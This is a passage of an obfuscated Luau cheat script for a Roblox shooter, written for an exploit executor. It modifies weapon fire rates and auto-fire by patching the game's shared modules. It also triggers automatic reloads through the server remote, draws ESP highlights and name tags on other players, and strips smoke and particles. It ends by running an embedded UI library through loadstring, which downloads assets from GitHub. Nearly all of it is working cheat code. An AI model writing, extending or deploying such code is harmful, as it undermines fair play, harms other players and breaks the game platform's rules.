		if _lc and _lc ~= "None" then
			local _ll = _e:FindFirstChild(_lb)
			if not _ll then
				setSkybox(_lc)
			end
		end
	end
end)
local _lm = false
local _ln = Color3.fromRGB((255), (255), (0))
function setCustomBulletColorEnabled(_lo)
	_lm = _lo
end
function setBulletColorRGB(_lp)
	_ln = _lp
end
local _lq = game:GetService("ReplicatedStorage")
local _lr = game:GetService("Debris")
local _ls = game:GetService("TweenService")
local _lt = TweenInfo.new(0.8, Enum.EasingStyle.Quad, Enum.EasingDirection.In)
local _lu = TweenInfo.new(2.8, Enum.EasingStyle.Quad, Enum.EasingDirection.In)
pcall(function()
	local _lv = _lq:WaitForChild("SharedModules", (5))
	if not _lv then
		return
	end
	local _lw = _lv:WaitForChild("GunTracers", (5))
	if not _lw then
		return
	end
	local _lx = require(_lw)
	function _lx.createTaser(_ly, _lz)
		local _lA = (_ly - _lz).magnitude
		local _lB = (_ly + _lz) / (2)
		local _lC = Instance.new("Part")
		_lC.Name = "RayPart"
		_lC.Material = Enum.Material.Neon
		_lC.Anchored = true
		_lC.Transparency = 0.5
		_lC.formFactor = Enum.FormFactor.Custom
		_lC.Size = Vector3.new(0.2, 0.2, _lA)
		_lC.CFrame = CFrame.new(_lB, _lz)
		_lC.CanCollide = false
		_lC.CanQuery = false
		_lC.CanTouch = false
		if _lm then
			_lC.Color = _ln
		else
			_lC.BrickColor = BrickColor.new("Cyan")
		end
		_lr:AddItem(_lC, (2))
		local _lD = Instance.new("SurfaceLight", _lC)
		_lD.Color = _lm and _ln or Color3.fromRGB((0), (234), (255))
		_lD.Range = (7)
		_lD.Face = "Bottom"
		_lD.Brightness = (5)
		_lD.Angle = (180)
		_ls:Create(_lC, _lt, {
			Transparency = (1)
		}):Play()
		_ls:Create(_lD, _lt, {
			Brightness = (0)
		}):Play()
		_lC.Parent = workspace.CurrentCamera
	end
	function _lx.createSniper(_lE, _lF)
		local _lG = (_lE - _lF).magnitude
		local _lH = (_lE + _lF) / (2)
		local _lI = Instance.new("Part")
		_lI.Name = "RayPart"
		_lI.Material = Enum.Material.Neon
		_lI.Anchored = true
		_lI.Transparency = 0.5
		_lI.formFactor = Enum.FormFactor.Custom
		_lI.Size = Vector3.new(0.17, 0.17, _lG)
		_lI.CFrame = CFrame.new(_lH, _lF)
		_lI.CanCollide = false
		_lI.CanQuery = false
		_lI.CanTouch = false
		if _lm then
			_lI.Color = _ln
		else
			_lI.BrickColor = BrickColor.new("Medium stone grey")
		end
		_lr:AddItem(_lI, (4))
		_ls:Create(_lI, _lu, {
			Transparency = (1)
		}):Play()
		_lI.Parent = workspace.CurrentCamera
	end
	function _lx.createBullet(_lJ, _lK)
		local _lL = (_lJ - _lK).magnitude
		local _lM = (_lJ + _lK) / (2)
		local _lN = Instance.new("Part")
		_lN.Name = "RayPart"
		_lN.Material = Enum.Material.Neon
		_lN.Anchored = true
		_lN.Transparency = 0.5
		_lN.formFactor = Enum.FormFactor.Custom
		_lN.Size = Vector3.new(0.1, 0.1, _lL)
		_lN.CFrame = CFrame.new(_lM, _lK)
		_lN.CanCollide = false
		_lN.CanQuery = false
		_lN.CanTouch = false
		if _lm then
			_lN.Color = _ln
		else
			_lN.BrickColor = BrickColor.Yellow()
		end
		_lr:AddItem(_lN, 0.05)
		_lN.Parent = workspace.CurrentCamera
	end
end)
local _lO = nil
pcall(function()
	_lO = game:GetService("ReplicatedStorage"):WaitForChild("SharedModules", (5)):WaitForChild("ToolProperties", (5))
end)
local _lP = {
	"AK-47",
	"Remington 870",
	"M9",
	"M700",
	"M4A1",
	"FAL",
	"MP5",
	"Revolver"
}
local function _lQ(_lR)
	if not _lR or not _lR:IsA("Tool") then
		return
	end
	if not table.find(_lP, _lR.Name) then
		return
	end
	if not _l.GunModEnabled then
		return
	end
	_lR:SetAttribute("AutoFire", _l.AutoFire == true)
	if _l.FastFirerateEnabled then
		local _lS = _l.FireRateValue or 0.01
		_lR:SetAttribute("FireRate", _lS)
		if _lO then
			pcall(function()
				local _lT = _lO:FindFirstChild(_lR.Name)
				if _lT then
					local _lU = require(_lT)
					_lU.FireRate = _lS
					_lU.AutoFire = _l.AutoFire == true
				end
			end)
		end
	end
end
local function _lV()
	local _lW = _g.Character
	if _lW then
		for _lX, _lY in ipairs(_lW:GetChildren()) do
			_lQ(_lY)
		end
	end
	local _lZ = _g:FindFirstChild("Backpack")
	if _lZ then
		for _ma, _mb in ipairs(_lZ:GetChildren()) do
			_lQ(_mb)
		end
	end
end
local function _mc(_md)
	if not _md then
		return
	end
	_md.ChildAdded:Connect(function(_me)
		task.wait(0.05)
		_lQ(_me)
	end)
end
_mc(_g:FindFirstChild("Backpack"))
if _g.Character then
	_mc(_g.Character)
end
_g.CharacterAdded:Connect(function(_mf)
	_mc(_mf)
	task.wait(0.3)
	_lV()
end)
getgenv().SetGunModEnabled = function(_mg)
	_l.GunModEnabled = _mg == true
	_lV()
end
getgenv().SetGunModAutoFire = function(_mh)
	_l.AutoFire = _mh == true
	_lV()
end
getgenv().SetGunModFastFirerate = function(_mi)
	_l.FastFirerateEnabled = _mi == true
	_lV()
end
getgenv().SetGunModFireRate = function(_mj)
	_l.FireRateValue = _mj
	if _l.FastFirerateEnabled then
		_lV()
	end
end
local _mk = nil
pcall(function()
	local _ml = _jM:WaitForChild("GunRemotes", (5))
	if _ml then
		_mk = _ml:WaitForChild("FuncReload", (5))
	end
end)
local _mm = {}
local function _mn(_mo)
	if not _mo or not _mk then
		return
	end
	if _mm[_mo] then
		return
	end
	local _mp = _mo:GetAttribute("Local_ReloadSession") or (0)
	if _mp ~= (0) then
		return
	end
	local _mq = _mo:GetAttribute("Behavior")
	local _mr = _mo:GetAttribute("StoredAmmo")
	if _mq == "Sniper" and _mr and _mr <= (0) then
		return
	end
	_mm[_mo] = true
	local _ms = _mo:GetAttribute("ReloadTime") or (1)
	local _mt = tick()
	_mo:SetAttribute("Local_ReloadSession", _mt)
	task.spawn(function()
		_mk:InvokeServer()
	end)
	task.delay(_ms, function()
		if _mo:GetAttribute("Local_ReloadSession") == _mt then
			if _mq == "Sniper" then
				local _mu = _mo:GetAttribute("Local_CurrentAmmo") or (0)
				local _mv = _mo:GetAttribute("MaxAmmo") or (1)
				local _mw = _mo:GetAttribute("StoredAmmo") or (0)
				if _mu < _mv then
					_mo:SetAttribute("Local_CurrentAmmo", (1))
					_jY(_mo, (1))
				end
			else
				local _mx = _mo:GetAttribute("MaxAmmo") or (0)
				_mo:SetAttribute("Local_CurrentAmmo", _mx)
				_jY(_mo, _mx)
			end
			_mo:SetAttribute("Local_ReloadSession", (0))
		end
		_mm[_mo] = nil
	end)
end
_c.Heartbeat:Connect(function()
	if not _l.AutoReloadEnabled then
		return
	end
	local _my = _jR()
	if not _my then
		return
	end
	if not table.find(_lP, _my.Name) then
		return
	end
	local _mz = _my:GetAttribute("Local_CurrentAmmo") or (0)
	local _mA = _my:GetAttribute("Local_ReloadSession") or (0)
	if _mz > (0) or _mA ~= (0) then
		return
	end
	_mn(_my)
end)
getgenv().SetAutoReloadEnabled = function(_mB)
	_l.AutoReloadEnabled = _mB == true
end
local _mC = {
	Enabled = false,
	Color = Color3.fromRGB((255), (255), (255)),
	Transparency = (0),
	Material = Enum.Material.SmoothPlastic,
	TextureEnabled = false,
	TextureId = "",
}
local _mD = {}
local _mE = {
	"AK-47",
	"Remington 870",
	"M9",
	"M700",
	"M4A1",
	"FAL",
	"MP5",
	"Revolver"
}
local _mF = {
	"Handle",
	"Muzzle"
}
local _mG = {
	ForceField = Enum.Material.ForceField,
	SmoothPlastic = Enum.Material.SmoothPlastic,
	DiamondPlate = Enum.Material.DiamondPlate,
	Metal = Enum.Material.Metal,
	Marble = Enum.Material.Marble,
	Neon = Enum.Material.Neon,
}
local _mH = {
	Matrix = "rbxassetid://108962544192848",
	["Blue Void"] = "rbxassetid://127882926538331",
	["Classic blue White"] = "rbxassetid://80810460581216",
	["Green and Black"] = "rbxassetid://124882447520456",
	White = "rbxassetid://121082905685777",
	["Blue sky's with White Guns"] = "rbxassetid://84745365197133",
	["Water Skin"] = "rbxassetid://119639132290940",
	Aurora = "rbxassetid://124100490232201",
	["Epic White"] = "rbxassetid://100880863815885",
	["Pink White"] = "rbxassetid://95856803518597",
	["Blue Stars"] = "rbxassetid://118405531972534",
}
local function _mI(_mJ)
	for _mK, _mL in ipairs(_mJ:GetDescendants()) do
		if _mL:IsA("BasePart") and not table.find(_mF, _mL.Name) and not _mD[_mL] then
			_mD[_mL] = {
				Color = _mL.Color,
				Material = _mL.Material,
				Transparency = _mL.Transparency,
				TextureID = _mL:IsA("MeshPart") and _mL.TextureID or nil,
			}
		end
	end
end
local function _mM(_mN)
	if not _mN or not _mN:IsA("Tool") then
		return
	end
	if not table.find(_mE, _mN.Name) then
		return
	end
	_mI(_mN)
	for _mO, _mP in ipairs(_mN:GetDescendants()) do
		if _mP:IsA("BasePart") and not table.find(_mF, _mP.Name) then
			if _mC.Enabled then
				_mP.Color = _mC.Color
				_mP.Material = _mC.Material
				_mP.Transparency = _mC.Transparency
			else
				local _mQ = _mD[_mP]
				if _mQ then
					_mP.Color = _mQ.Color
					_mP.Material = _mQ.Material
					_mP.Transparency = _mQ.Transparency
				end
			end
			if _mP:IsA("MeshPart") then
				if _mC.TextureEnabled and _mC.TextureId ~= "" then
					_mP.TextureID = _mC.TextureId
				else
					local _mR = _mD[_mP]
					if _mR and _mR.TextureID then
						_mP.TextureID = _mR.TextureID
					end
				end
			end
		end
	end
end
local function _mS()
	local _mT = _g.Character
	if _mT then
		for _mU, _mV in ipairs(_mT:GetChildren()) do
			_mM(_mV)
		end
	end
	local _mW = _g:FindFirstChild("Backpack")
	if _mW then
		for _mX, _mY in ipairs(_mW:GetChildren()) do
			_mM(_mY)
		end
	end
end
local function _mZ(_na)
	if not _na then
		return
	end
	_na.ChildAdded:Connect(function(_nb)
		task.wait(0.05)
		_mM(_nb)
	end)
end
_mZ(_g:FindFirstChild("Backpack"))
if _g.Character then
	_mZ(_g.Character)
end
_g.CharacterAdded:Connect(function(_nc)
	_mZ(_nc)
	task.wait(0.3)
	_mS()
end)
getgenv().SetWeaponColorEnabled = function(_nd)
	_mC.Enabled = _nd == true
	_mS()
end
getgenv().SetWeaponColorRGB = function(_ne)
	_mC.Color = _ne
	if _mC.Enabled then
		_mS()
	end
end
getgenv().SetWeaponTransparency = function(_nf)
	_mC.Transparency = _nf
	if _mC.Enabled then
		_mS()
	end
end
getgenv().SetWeaponMaterial = function(_ng)
	_mC.Material = _mG[_ng] or Enum.Material.SmoothPlastic
	if _mC.Enabled then
		_mS()
	end
end
getgenv().SetWeaponTextureEnabled = function(_nh)
	_mC.TextureEnabled = _nh == true
	_mS()
end
getgenv().SetWeaponTexture = function(_ni)
	_mC.TextureId = _mH[_ni] or ""
	if _mC.TextureEnabled then
		_mS()
	end
end
local _nj = game:GetService("TweenService")
local _nk = Instance.new("ScreenGui")
_nk.Name = "KillEffectGui"
_nk.ResetOnSpawn = false
_nk.IgnoreGuiInset = true
_nk.DisplayOrder = (999)
_nk.Parent = _g:WaitForChild("PlayerGui")
local _nl = Instance.new("Frame")
_nl.Name = "KillEffectFrame"
_nl.AnchorPoint = Vector2.new(0.5, 0.5)
_nl.Position = UDim2.fromScale(0.5, 0.5)
_nl.Size = UDim2.fromScale((1), (1))
_nl.BackgroundColor3 = _l.KillEffectColor
_nl.BackgroundTransparency = (1)
_nl.BorderSizePixel = (0)
_nl.ZIndex = (999)
_nl.Parent = _nk
local _nm
local function _nn()
	local _no = workspace.CurrentCamera and workspace.CurrentCamera.ViewportSize
	if _no then
		_nl.Size = UDim2.fromOffset(_no.X, _no.Y)
	end
end
_nn()
if workspace.CurrentCamera then
	_nm = workspace.CurrentCamera:GetPropertyChangedSignal("ViewportSize"):Connect(_nn)
end
workspace:GetPropertyChangedSignal("CurrentCamera"):Connect(function()
	if _nm then
		_nm:Disconnect()
	end
	if workspace.CurrentCamera then
		_nm = workspace.CurrentCamera:GetPropertyChangedSignal("ViewportSize"):Connect(_nn)
		_nn()
	end
end)
local _np = false
function playKillEffect()
	if not _l.KillEffectEnabled then
		return
	end
	if _np then
		return
	end
	_np = true
	_nl.BackgroundColor3 = _l.KillEffectColor
	_nl.BackgroundTransparency = (1)
	local _nq = _l.KillEffectFadeDuration or 0.25
	local _nr = _nj:Create(_nl, TweenInfo.new(_nq / (2), Enum.EasingStyle.Sine, Enum.EasingDirection.Out), {
		BackgroundTransparency = 0.4
	})
	local _ns = _nj:Create(_nl, TweenInfo.new(_nq / (2), Enum.EasingStyle.Sine, Enum.EasingDirection.In), {
		BackgroundTransparency = (1)
	})
	_nr:Play()
	_nr.Completed:Wait()
	_ns:Play()
	_ns.Completed:Wait()
	_np = false
end
getgenv().SetKillEffectEnabled = function(_nt)
	_l.KillEffectEnabled = _nt == true
end
getgenv().SetKillEffectColor = function(_nu)
	_l.KillEffectColor = _nu
end
getgenv().SetKillEffectFadeDuration = function(_nv)
	_l.KillEffectFadeDuration = _nv
end
getgenv().SetKillLogsEnabled = function(_nw)
	_l.KillLogsEnabled = _nw == true
end
getgenv().SetHitLogsEnabled = function(_nx)
	_l.HitLogsEnabled = _nx == true
end
local _ny = game:GetService("ReplicatedStorage")
local function _nz(_nA)
	local _nB, _nC, _nD, _nE = _nA:match("^(.-)%s*%(@(.-)%)%s*killed%s+(.-)%s+with%s+(.+)$")
	return _nB, _nC, _nD, _nE
end
local function _nF(_nG)
	if not _nG:IsA("IntValue") then
		return
	end
	local _nH, _nI, _nJ, _nK = _nz(_nG.Name)
	if not _nH then
		return
	end
	if _l.KillLogsEnabled then
		Library:Notify({
			Title = "Kill Logs",
			Description = _nH .. " killed " .. _nJ .. " with " .. _nK,
			Time = (4),
		})
	end
	if _nI == _g.Name then
		task.spawn(playKillEffect)
		playKillSound()
	end
end
local _nL = _ny:WaitForChild("Killfeed", (10))
if _nL then
	_nL.ChildAdded:Connect(_nF)
end
function applyESP(_nM)
	if _nM == _g then
		return
	end
	local _nN = _nM.Character
	if not _nN then
		return
	end
	local _nO = _nN:FindFirstChildOfClass("Humanoid")
	if not _nO or _nO.Health <= (0) then
		return
	end
	local _nP = Color3.fromRGB((255), (0), (0))
	if _nM.TeamColor then
		_nP = _nM.TeamColor.Color
	elseif _nM.Team and _nM.Team.TeamColor then
		_nP = _nM.Team.TeamColor.Color
	end
	local _nQ = _nN:FindFirstChild("ESPHighlight")
	if not _nQ then
		_nQ = Instance.new("Highlight", _nN)
		_nQ.Name = "ESPHighlight"
	end
	_nQ.FillColor = _nP
	_nQ.FillTransparency = 0.85
	_nQ.OutlineColor = _nP
	_nQ.OutlineTransparency = (0)
	local _nR = _nN:FindFirstChild("Head")
	if _nR then
		local _nS = _nR:FindFirstChild("ESPNameTag")
		if not _l.ESPNamesEnabled then
			if _nS then
				_nS:Destroy()
			end
		elseif not _nS then
			_nS = Instance.new("BillboardGui", _nR)
			_nS.Name = "ESPNameTag"
			_nS.Size = UDim2.new((0), (200), (0), (30))
			_nS.StudsOffset = Vector3.new((0), 2.5, (0))
			_nS.AlwaysOnTop = true
			local _nT = Instance.new("TextLabel", _nS)
			_nT.Name = "NameLabel"
			_nT.BackgroundTransparency = (1)
			_nT.Size = UDim2.new((1), (0), (1), (0))
			_nT.Text = _nM.DisplayName .. " (@" .. _nM.Name .. ")"
			_nT.TextColor3 = _l.ESPTextColor or Color3.fromRGB((255), (255), (255))
			_nT.Font = Enum.Font.GothamBold
			_nT.TextSize = _l.ESPNameTextSize or (12)
			_nT.TextStrokeTransparency = (0)
			_nT.TextStrokeColor3 = Color3.fromRGB((0), (0), (0))
		end
	end
end
function removeESP(_nU)
	if _nU.Character then
		local _nV = _nU.Character:FindFirstChild("ESPHighlight")
		if _nV then
			_nV:Destroy()
		end
		local _nW = _nU.Character:FindFirstChild("Head")
		if _nW then
			local _nX = _nW:FindFirstChild("ESPNameTag")
			if _nX then
				_nX:Destroy()
			end
			local _nY = _nW:FindFirstChild("ESPTargetNameTag")
			if _nY then
				_nY:Destroy()
			end
		end
	end
end
function updateESP()
	if not _l.ESPEnabled then
		for _nZ, _oa in ipairs(_a:GetPlayers()) do
			if _oa ~= _g then
				removeESP(_oa)
			end
		end
		return
	end
	for _ob, _oc in ipairs(_a:GetPlayers()) do
		if _oc ~= _g then
			applyESP(_oc)
		end
	end
end
_a.PlayerAdded:Connect(function(_od)
	_od.CharacterAdded:Connect(function()
		if _l.ESPEnabled then
			task.wait(0.5)
			applyESP(_od)
		end
	end)
end)
_a.PlayerRemoving:Connect(function(_oe)
	removeESP(_oe)
	_x(_oe)
end)
local _of = nil
function setFOVColorRGB(_og)
	if _of then
		_of:Disconnect()
		_of = nil
	end
	_l.FOVColor = _og
	if _s and _s:FindFirstChild("UIStroke") then
		_s.UIStroke.Color = _og
	end
end
function setFogColorRGB(_oh)
	_e.FogColor = _oh
end
function setTracerColorRGB(_oi)
	_l.TracerColor = _oi
end
function setESPTargetColorRGB(_oj)
	_l.ESPTargetColor = _oj
end
function setESPTextColor(_ok)
	_l.ESPTextColor = _ok
end
function setESPTargetTextColor(_ol)
	_l.ESPTargetTextColor = _ol
end
local _om = {
	["Silenced Shot"] = {
		ShootSound = 9341262362
	},
	["Bubble Shot"] = {
		ShootSound = 109244508089412
	},
	["Laser Shot"] = {
		ShootSound = 109075387966089
	},
	["Dart Gun"] = {
		ShootSound = 5924183835
	},
	["Energy Shot"] = {
		ShootSound = 113363294416214
	},
	["Neverlose"] = {
		ShootSound = 82938206376993
	},
}
local _on = nil
local _oo = {
	"AK-47",
	"Remington 870",
	"M9",
	"M700",
	"M4A1",
	"FAL",
	"MP5",
	"Revolver"
}
local function _op(_oq)
	if not _oq or not _oq:IsA("Tool") then
		return
	end
	if not table.find(_oo, _oq.Name) then
		return
	end
	local _or = _oq:FindFirstChild("Handle")
	if not _or then
		return
	end
	local _os = _or:FindFirstChild("ShootSound")
	if not _os then
		return
	end
	if not _on then
		return
	end
	local _ot = _om[_on]
	if not _ot or not _ot.ShootSound then
		return
	end
	_os.SoundId = "rbxassetid://" .. _ot.ShootSound
end
local function _ou()
	local _ov = _g.Character
	if _ov then
		for _ow, _ox in ipairs(_ov:GetChildren()) do
			if _ox:IsA("Tool") then
				_op(_ox)
			end
		end
	end
	local _oy = _g:FindFirstChild("Backpack")
	if _oy then
		for _oz, _oA in ipairs(_oy:GetChildren()) do
			if _oA:IsA("Tool") then
				_op(_oA)
			end
		end
	end
end
getgenv().SetWeaponSoundPack = function(_oB)
	if typeof(_oB) == "table" then
		return
	end
	if _oB == "None" or not _oB then
		_on = nil
	else
		_on = _oB
	end
	_ou()
end
local function _oC(_oD)
	if not _oD then
		return
	end
	_oD.ChildAdded:Connect(function(_oE)
		if _oE:IsA("Tool") then
			task.wait()
			_op(_oE)
		end
	end)
end
_oC(_g:FindFirstChild("Backpack"))
if _g.Character then
	_oC(_g.Character)
end
_g.CharacterAdded:Connect(function(_oF)
	_oC(_oF)
	task.wait(0.5)
	_ou()
end)
local _oG = {
	["TF2 Hit"] = 137392628136734,
	["Metal Bat Hit"] = 114303603199822,
	["Neverlose"] = 82938206376993,
	["Minecraft Hit 1"] = 135478009117226,
	["Minecraft Hit 2"] = 4018616850,
	["MLG Hit"] = 109817519733426,
	["Fahhh Hit"] = 139259088251978,
	["Xbox Live Notification"] = 117934611310434,
	["Rust"] = (1255049890 - 9428),
	["Fatality"] = 6534947869,
	["Skeet"] = 5633695679,
	["Pick"] = (1347136583 + 3444),
	["Creepy Bell"] = 98025615996882,
}
local _oH = {
	["Fahhh"] = 93458245768554,
	["Epic Kill 1"] = 87039942244697,
	["Epic Kill 2"] = 75248488088600,
	["Laugh"] = 87825295777427,
	["Cat Laughing Meme"] = 133312610824902,
	["Goofy Laugh"] = 128132519337195,
	["PVZ Laugh"] = 137716148492089,
	["CoD Kaboom"] = 7358219350,
	["You are a Idiot"] = 3200130016,
	["Creepy Bell"] = 98025615996882,
	["Vine Boom"] = 140367458608473,
	["RDR2 Low Honor"] = 126973996863873,
	["Get Out"] = 138093000712523,
	["Diahrrea Sound"] = 130990339683290,
	["Goku Prowler"] = 131169447699141,
	["iPhone Ding"] = 120612883125769,
	["Bark Fart"] = 124264573696620,
	["Enrique"] = 129084748747846,
	["Fatality 2"] = 97439296876895,
}
local _oI = false
local _oJ = false
local _oK = nil
local _oL = nil
local _oM = Instance.new("Sound")
_oM.Name = "HitSoundTemplate"
_oM.Volume = (1)
local _oN = Instance.new("Sound")
_oN.Name = "KillSoundTemplate"
_oN.Volume = (1)
local _oO = game:GetService("Debris")
function playHitSound()
	if not _oI or not _oK then
		return
	end
	local _oP = Instance.new("Sound")
	_oP.Name = "HitSoundClone"
	_oP.SoundId = "rbxassetid://" .. _oK
	_oP.Volume = (1)
	_oP.Parent = workspace.CurrentCamera
	_oP:Play()
	_oP.Ended:Connect(function()
		_oP:Destroy()
	end)
	_oO:AddItem(_oP, (5))
end
function playKillSound()
	if not _oJ or not _oL then
		return
	end
	_oN.SoundId = "rbxassetid://" .. _oL
	local _oQ = _oN:Clone()
	_oQ.Parent = workspace.CurrentCamera
	_oQ:Play()
	_oQ.Ended:Connect(function()
		_oQ:Destroy()
	end)
	_oO:AddItem(_oQ, (5))
end
getgenv().SetCustomHitSoundEnabled = function(_oR)
	_oI = _oR == true
end
getgenv().SetCustomKillSoundEnabled = function(_oS)
	_oJ = _oS == true
end
getgenv().SetHitSound = function(_oT)
	if typeof(_oT) == "table" then
		return
	end
	_oK = _oG[_oT]
end
getgenv().SetKillSound = function(_oU)
	if typeof(_oU) == "table" then
		return
	end
	_oL = _oH[_oU]
end
local _oV = true
local _oW = true
local function _oX(_oY)
	if not _oY or not _oY.Parent then
		return
	end
	if _oV and _oY:IsA("Smoke") then
		pcall(function()
			_oY:Destroy()
		end)
		return
	end
	if _oW and _oY:IsA("ParticleEmitter") then
		pcall(function()
			_oY:Destroy()
		end)
	end
end
for _oZ, _pa in ipairs(workspace:GetDescendants()) do
	_oX(_pa)
end
workspace.DescendantAdded:Connect(function(_pb)
	task.defer(function()
		if _pb.Parent then
			_oX(_pb)
		end
	end)
end)
local function _pc()
	local _pd = workspace:FindFirstChildOfClass("Terrain")
	if not _pd then
		return
	end
	for _pe, _pf in ipairs(_pd:GetChildren()) do
		if _pf:IsA("Clouds") then
			_pf.Enabled = false
			_pf.Cover = (0)
			_pf.Density = (0)
		end
	end
end
_pc()
task.spawn(function()
	while true do
		task.wait(0.5)
		_pc()
	end
end)
_g.CharacterAdded:Connect(function(_pg)
	task.wait(0.4)
	if _lc and _lc ~= "None" then
		setSkybox(_lc)
	end
	_pc()
end)
local function _ph()
	local _pi = "unknown"
	local function _pj(_pk, _pl)
		local _po, _pp = pcall(function()
			if not _pk or #_pk < (100) then
				error("empty source")
			end
			local _pm, _pn = loadstring(_pk)
			if not _pm then
				error("compile: " .. tostring(_pn))
			end
			return _pm()
		end)
		if _po then
			return true
		end
		_pi = tostring(_pl) .. ": " .. tostring(_pp)
		warn("[UI] " .. _pi)
		return false
	end
	local _pq =[====[
local Library = loadstring([==[local cloneref = (cloneref or clonereference or function(instance: any)
    return instance
end)
local CoreGui: CoreGui = cloneref(game:GetService("CoreGui"))
local GuiService: GuiService = cloneref(game:GetService("GuiService"))
local Players: Players = cloneref(game:GetService("Players"))
local RunService: RunService = cloneref(game:GetService("RunService"))
local SoundService: SoundService = cloneref(game:GetService("SoundService"))
local UserInputService: UserInputService = cloneref(game:GetService("UserInputService"))
local TextService: TextService = cloneref(game:GetService("TextService"))
local Teams: Teams = cloneref(game:GetService("Teams"))
local TweenService: TweenService = cloneref(game:GetService("TweenService"))

local getgenv = getgenv or function()
    return shared
end
local setclipboard = setclipboard or nil
local protectgui = protectgui or (syn and syn.protect_gui) or function() end
local gethui = gethui or function()
    return CoreGui
end

local LocalPlayer = Players.LocalPlayer or Players.PlayerAdded:Wait()
local Mouse = cloneref(LocalPlayer:GetMouse())

local Labels = {}
local Buttons = {}
local Toggles = {}
local Options = {}
local Tooltips = {}

local BaseURL = "https://raw.githubusercontent.com/deividcomsono/Obsidian/refs/heads/main/"
local CustomImageManager = {}
local CustomImageManagerAssets = {
    TransparencyTexture = {
        RobloxId = 139785960036434,
        Path = "Obsidian/assets/TransparencyTexture.png",
        URL = BaseURL .. "assets/TransparencyTexture.png",

        Id = nil,
    },

    SaturationMap = {
        RobloxId = 4155801252,
        Path = "Obsidian/assets/SaturationMap.png",
        URL = BaseURL .. "assets/SaturationMap.png",

        Id = nil,
    },

    LoadingIcon = {
        RobloxId = 97544096941083,
        Path = "Obsidian/assets/LoadingIcon.png",
        URL = BaseURL .. "assets/LoadingIcon.png",

        Id = nil,
    },

    CheckIcon = {
        RobloxId = 97682394690683,
        Path = "Obsidian/assets/CheckIcon.png",
        URL = BaseURL .. "assets/CheckIcon.png",

        Id = nil,
    },
}
do
    local function RecursiveCreatePath(Path: string, IsFile: boolean?)
        if not isfolder or not makefolder then
            return
        end

        local Segments = Path:split("/")
        local TraversedPath = ""

        if IsFile then
            table.remove(Segments, #Segments)
        end

        for _, Segment in ipairs(Segments) do
            if not isfolder(TraversedPath .. Segment) then
                makefolder(TraversedPath .. Segment)
            end

            TraversedPath = TraversedPath .. Segment .. "/"
        end

        return TraversedPath
    end

    function CustomImageManager.AddAsset(
        AssetName: string,
        RobloxAssetId: number,
        URL: string,
        ForceRedownload: boolean?
    )
        if CustomImageManagerAssets[AssetName] ~= nil then
            error(string.format("Asset %q already exists", AssetName))
        end

        assert(typeof(RobloxAssetId) == "number", "RobloxAssetId must be a number")

        CustomImageManagerAssets[AssetName] = {
            RobloxId = RobloxAssetId,
            Path = string.format("Obsidian/custom_assets/%s", AssetName),
            URL = URL,

            Id = nil,
        }

        CustomImageManager.DownloadAsset(AssetName, ForceRedownload)
    end

    function CustomImageManager.GetAsset(AssetName: string)
        if not CustomImageManagerAssets[AssetName] then
            return nil
        end

        local AssetData = CustomImageManagerAssets[AssetName]
        if AssetData.Id then
            return AssetData.Id
        end

        local AssetID = string.format("rbxassetid://%s", AssetData.RobloxId)

        if getcustomasset then
            local Success, NewID = pcall(getcustomasset, AssetData.Path)

            if Success and NewID then
                AssetID = NewID
            end
        end

        AssetData.Id = AssetID
        return AssetID
    end

    function CustomImageManager.DownloadAsset(AssetName: string, ForceRedownload: boolean?)
        if not getcustomasset or not writefile or not isfile then
            return false, "missing functions"
        end

        local AssetData = CustomImageManagerAssets[AssetName]

        RecursiveCreatePath(AssetData.Path, true)

        if ForceRedownload ~= true and isfile(AssetData.Path) then
            return true, nil
        end

        local success, errorMessage = pcall(function()
            writefile(AssetData.Path, game:HttpGet(AssetData.URL))
        end)

        return success, errorMessage
    end

    for AssetName, _ in CustomImageManagerAssets do
        CustomImageManager.DownloadAsset(AssetName)
    end
end

local Library = {
    LocalPlayer = LocalPlayer,
    IsRobloxFocused = true,

    --// Device \\--
    DevicePlatform = nil,
    IsMobile = false,

    --// Obsidian Windows \\--
    ScreenGui = nil,
    Floats = nil,
    Overlay = nil,

    Window = nil,
    WindowContainer = nil,

    --// Search \\--
    SearchText = "",
    Searching = false,
    GlobalSearch = false,
    LastSearchTab = nil,

    --// Tabs \\--
    ActiveTab = nil,
    PreviousTab = nil,
    Tabs = {},
    TabButtons = {},

    --// Dependency Boxes \\--
    DependencyBoxes = {},

    --// Keybinds Frame \\--
    KeybindFrame = nil,
    KeybindContainer = nil,
    KeybindToggles = {},

    --// Notifications \\--
    Notifications = {},
    NotifySide = "Right",
    NotifyTweenInfo = TweenInfo.new(0.25, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),

    --// Dialogues \\--
    Dialogues = {},
    ActiveDialog = nil,

    --// Loading Window \\--
    ActiveLoading = nil,

    --// Context Menu \\--
    ContextMenus = {}, 

    --// Corners \\--
    Corners = {},
    SpecificCorners = {},

    --// Animations \\--
    TweenInfo = TweenInfo.new(0.1, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),

    TabTransitionInfo = TweenInfo.new(0.22, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
    TabSwipeOffset = 26,
    TabSwipeFrom = "bottom",

    WindowAnimationInfo = TweenInfo.new(0.35, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
    DropdownTransitionInfo = TweenInfo.new(0.18, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
    KeyPickerTransitionInfo = TweenInfo.new(0.15, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),

    GroupboxTweenInfo = TweenInfo.new(0.2, Enum.EasingStyle.Quad, Enum.EasingDirection.Out),
    RotatingChevronTweenInfo = TweenInfo.new(0.3, Enum.EasingStyle.Back, Enum.EasingDirection.Out),

    Animations = {
        ToggleWindow = false,
        TabSwitch = false,
        Groupbox = false,
        Dropdown = false,
        KeyPicker = false
    },

    --// States \\--
    Toggled = false,
    Unloaded = false,

    --// Elements \\--
    Labels = Labels,
    Buttons = Buttons,
    Toggles = Toggles,
    Options = Options,

    --// Options \\--
    ToggleKeybind = Enum.KeyCode.RightControl,
    ShowToggleFrameInKeybinds = true,

    NotifyOnError = false,
    ShowCustomCursor = true,
    ForceCheckbox = false,

    CantDragForced = false,
    DraggableElements = {},

    --// Pop Out \\--
    PopOutSnapDistance = 80,
    PopOutDragThreshold = 8,
    PopOutHoldTime = 0.15,

    --// Signals \\--
    Signals = {},
    UnloadSignals = {},

    OriginalMinSize = Vector2.new(480, 360),
    MinSize = Vector2.new(480, 360),
    DPIScale = 1,
    CornerRadius = 4,

    --// Scheme \\--
    IsLightTheme = false,
    Scheme = {
        BackgroundColor = Color3.fromRGB(15, 15, 15),
        MainColor = Color3.fromRGB(25, 25, 25),
